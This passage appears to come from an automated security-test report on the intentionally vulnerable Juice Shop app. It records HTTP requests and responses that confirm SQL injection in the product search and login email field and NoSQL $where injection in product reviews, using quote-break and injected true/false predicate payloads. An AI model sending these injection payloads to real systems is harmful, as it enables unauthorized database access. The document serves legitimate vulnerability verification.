GET /rest/products/search?⟦q=apple'⟧ HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 3** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: q=apple'' (balanced quote) returns normal 200 (first run)
Verifier's observation: no engine error
⟦q=apple''⟧: balanced/escaped quote pair used as the control
```

```http
GET /rest/products/search?⟦q=apple''⟧ HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 8** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: q=apple' again triggers SQL engine error (second run)
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 9** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: q=apple'' (balanced quote) again returns normal 200 (second run)
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 4** · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
Test agent: q=apple" (non-SQL metacharacter) returns normal 200
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple" HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
Test agent: q=apple` (non-SQL metacharacter) returns normal 200
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple` HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 5** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 7** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 11** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 13** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 10** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 12** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  crafted 500 · 200

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-007-8614c378589288f9-exchanges.json`, `evidence/T-007-8614c378589288f9-poc.har`, `evidence/T-007-8614c378589288f9-sql-injection-in-product-search-query-http-1.png`, `evidence/T-007-8614c378589288f9-sql-injection-in-product-search-query-http-2.png` · [test details](#details-t-007)

<a id="t-038"></a>
#### 🟥 T-038 · SQL injection in product search query — routes/search.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-24 10:50 UTC | [F-038](../assessment/appsec-assessment-juice-shop-standard.html#t-038) |

**What the test showed:** SQL injection through q, because only a syntax break in q makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 3, 9: no engine error; balanced '"', steps 5, 11: no engine error; balanced '`', steps 7, 13: no engine error; syntax break "'", steps 2, 8: engine error; syntax break '"', steps 4, 10: no engine error; syntax break '`', steps 6, 12: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **3** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **4** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **5** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **6** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **7** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **9** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **10** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-038-7b24a1570ee24ff4-sql-injection-in-product-search-query-http-1.png](evidence/T-038-7b24a1570ee24ff4-sql-injection-in-product-search-query-http-1.png)

![Evidence image evidence/T-038-7b24a1570ee24ff4-sql-injection-in-product-search-query-http-2.png](evidence/T-038-7b24a1570ee24ff4-sql-injection-in-product-search-query-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-038-7b24a1570ee24ff4-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 4, 5, 6, 7, 10, 11, 12, 13.

```text
Test agent's account: An unauthenticated request with q=apple' (an unbalanced single quote) breaks the backend SQL query and returns a 500 engine error, while the balanced counterpart q=apple'' returns a normal 200 response. This asymmetry, reproduced across two independent runs, proves the input is concatenated unescaped into the SQL statement, confirming the SQL injection.
```

**Attack · step 2** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Unbalanced single quote in q triggers a backend SQL error (status 500)
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 3** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Balanced double single-quote in q returns normal result (status 200)
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 8** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Repeat of the breaking single quote again returns status 500
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 9** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Repeat of the balanced control again returns status 200
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 5** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 7** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 11** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 13** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 4** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 6** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 10** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 12** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  crafted 500 · 200

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-038-7b24a1570ee24ff4-exchanges.json`, `evidence/T-038-7b24a1570ee24ff4-poc.har`, `evidence/T-038-7b24a1570ee24ff4-sql-injection-in-product-search-query-http-1.png`, `evidence/T-038-7b24a1570ee24ff4-sql-injection-in-product-search-query-http-2.png` · [test details](#details-t-038)

<a id="t-006"></a>
#### 🟥 T-006 · SQL injection in login query — routes/login.ts:34

**Verified** · confidence medium · 🔴 Critical, unchanged

**What the test showed:** A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-006)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-24 10:51 UTC | [F-006](../assessment/appsec-assessment-juice-shop-standard.html#t-006) |

**What the test showed:** SQL injection through email, because only a syntax break in email makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 4, 10: no engine error; balanced '"', steps 6, 12: no engine error; balanced '`', steps 8, 14: no engine error; syntax break "'", steps 3, 9: engine error; syntax break '"', steps 5, 11: no engine error; syntax break '`', steps 7, 13: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **4** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **5** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **6** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **7** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **8** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **9** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **10** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **11** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **12** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **13** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **14** | `POST /rest/user/login` | anonymous | 401, 26 bytes |

##### Evidence images

![Evidence image evidence/T-006-e8a5f551a4041f1e-sql-injection-in-login-query-http-1.png](evidence/T-006-e8a5f551a4041f1e-sql-injection-in-login-query-http-1.png)

![Evidence image evidence/T-006-e8a5f551a4041f1e-sql-injection-in-login-query-http-2.png](evidence/T-006-e8a5f551a4041f1e-sql-injection-in-login-query-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-006-e8a5f551a4041f1e-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept; the excerpt of step 10, whose answer is withheld or not kept; mark 1, which is not in the answer shown of step 3; mark 2, which is not in the answer shown of step 4. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 5, 6, 7, 8, 11, 12, 13, 14.

```text
Test agent's account: Posting an email value with a single unescaped quote to /rest/user/login causes a backend SQL engine error (HTTP 500), while the same payload with the quote balanced (two quotes) returns the normal 401 'invalid credentials' response. This behavioral difference, reproduced twice, proves the email field is concatenated unsanitized into the raw SQL query at routes/login.ts:34, confirming the SQL inj…
```

**Attack · step 3** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Unbalanced quote in email field breaks the SQL query
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf27484cf0@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 4** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Balanced quotes (closed literal) restore normal query parsing
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf27484cf0@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 9** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Repeat of unbalanced-quote break (control #2)
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf27484cf0@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 10** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat of balanced-quote control (#2)
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf27484cf0@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf27484cf0@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 8** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf27484cf0@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 12** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf27484cf0@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 14** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf27484cf0@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 5** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf27484cf0@example.com\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 7** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf27484cf0@example.com`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 11** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf27484cf0@example.com\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 13** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf27484cf0@example.com`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/user/login` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/user/login
Responses  crafted 500 · 401

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"
```

</details>

Cross-run key `routes/login.ts|CWE-89` · files: `evidence/T-006-e8a5f551a4041f1e-exchanges.json`, `evidence/T-006-e8a5f551a4041f1e-poc.har`, `evidence/T-006-e8a5f551a4041f1e-sql-injection-in-login-query-http-1.png`, `evidence/T-006-e8a5f551a4041f1e-sql-injection-in-login-query-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-006](../assessment/appsec-assessment-juice-shop-standard.html#t-006) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/login.ts|CWE-89`

### NoSQL injection

<a id="t-044"></a>
#### 🟥 T-044 · NoSQL $where injection in product reviews — routes/showProductReviews.ts:36

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-24 10:52 UTC | [F-044](../assessment/appsec-assessment-juice-shop-standard.html#t-044) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 12, 17: 2 entries; true condition, steps 13, 15, 18, 20: 2 entries; false condition, steps 14, 16, 19, 21: 0 entries. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1%27/reviews` | anonymous | 500, 2572 bytes |
| 7 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 8 | `GET /rest/products/1%27%20%26%26%20%28349826%3D%3D%3D349826%29%20%26%26%20%27vrf0b9bd771%…` | anonymous | 500, 2552 bytes |
| **12** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **13** | `GET /rest/products/1%20%26%26%20%28676357%3D%3D%3D676357%29/reviews` | anonymous | 200, 395 bytes |
| **14** | `GET /rest/products/1%20%26%26%20%28676357%3D%3D%3D683129%29/reviews` | anonymous | 200, 30 bytes |
| **15** | `GET /rest/products/1%20%26%26%20%28683129%21%3D%3D676357%29/reviews` | anonymous | 200, 395 bytes |
| **16** | `GET /rest/products/1%20%26%26%20%28683129%21%3D%3D683129%29/reviews` | anonymous | 200, 30 bytes |
| **17** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **18** | `GET /rest/products/1%20%26%26%20%28676357%3D%3D%3D676357%29/reviews` | anonymous | 200, 395 bytes |
| **19** | `GET /rest/products/1%20%26%26%20%28676357%3D%3D%3D683129%29/reviews` | anonymous | 200, 30 bytes |
| **20** | `GET /rest/products/1%20%26%26%20%28683129%21%3D%3D676357%29/reviews` | anonymous | 200, 395 bytes |
| **21** | `GET /rest/products/1%20%26%26%20%28683129%21%3D%3D683129%29/reviews` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-044-d64977c3a3d4b86e-nosql-where-injection-in-product-reviews-http-1.png](evidence/T-044-d64977c3a3d4b86e-nosql-where-injection-in-product-reviews-http-1.png)

![Evidence image evidence/T-044-d64977c3a3d4b86e-nosql-where-injection-in-product-reviews-http-2.png](evidence/T-044-d64977c3a3d4b86e-nosql-where-injection-in-product-reviews-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-044-d64977c3a3d4b86e-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: The id path parameter in GET /rest/products/:id/reviews is concatenated directly into a server-side MongoDB $where JavaScript predicate without sanitization. Injecting a true JS comparison into id still returns the normal reviews, while injecting a false JS comparison empties the result set, proving arbitrary JavaScript logic from the attacker-controlled parameter is evaluated by the database eng…
```

**Normal request · step 12** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline request with id=1 returns two reviews
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RFcEtT7xE3beBbdge","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"isfKQhCHRRG7WgZJK","liked":true}]}
```

**Attack · step 13** · `GET /rest/products/1%20%26%26%20%28676357%3D%3D%3D676357%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Injected id with true JS predicate (676357===676357) still returns both reviews
⟦1 && (676357===676357)⟧: injected JS true predicate in id parameter
```

```http
GET /rest/products/⟦1 && (676357===676357)⟧/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RFcEtT7xE3beBbdge","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"isfKQhCHRRG7WgZJK","liked":true}]}
```

**Attack · step 14** · `GET /rest/products/1%20%26%26%20%28676357%3D%3D%3D683129%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Injected id with false JS predicate (676357===683129) empties the result
⟦1 && (676357===683129)⟧: injected JS false predicate in id parameter
⟦"data":[]⟧: result set emptied by false predicate
```

```http
GET /rest/products/⟦1 && (676357===683129)⟧/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success",⟦"data":[]⟧}
```

**Control · step 15** · `GET /rest/products/1%20%26%26%20%28683129%21%3D%3D676357%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Second true predicate variant (683129!==676357) also returns both reviews
```

```http
GET /rest/products/1 && (683129!==676357)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RFcEtT7xE3beBbdge","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"isfKQhCHRRG7WgZJK","liked":true}]}
```

**Control · step 16** · `GET /rest/products/1%20%26%26%20%28683129%21%3D%3D683129%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second false predicate variant (683129!==683129) also empties result
```

```http
GET /rest/products/1 && (683129!==683129)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Normal request · step 17** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat baseline request with id=1 returns two reviews
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RFcEtT7xE3beBbdge","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"isfKQhCHRRG7WgZJK","liked":true}]}
```

**Outcome · step 18** · `GET /rest/products/1%20%26%26%20%28676357%3D%3D%3D676357%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat true predicate again returns both reviews, confirming stable control
```

```http
GET /rest/products/1 && (676357===676357)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RFcEtT7xE3beBbdge","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"isfKQhCHRRG7WgZJK","liked":true}]}
```

**Outcome · step 19** · `GET /rest/products/1%20%26%26%20%28676357%3D%3D%3D683129%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat false predicate again empties result, confirming stable control
```

```http
GET /rest/products/1 && (676357===683129)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 20** · `GET /rest/products/1%20%26%26%20%28683129%21%3D%3D676357%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat second true predicate variant returns both reviews
```

```http
GET /rest/products/1 && (683129!==676357)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RFcEtT7xE3beBbdge","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"isfKQhCHRRG7WgZJK","liked":true}]}
```

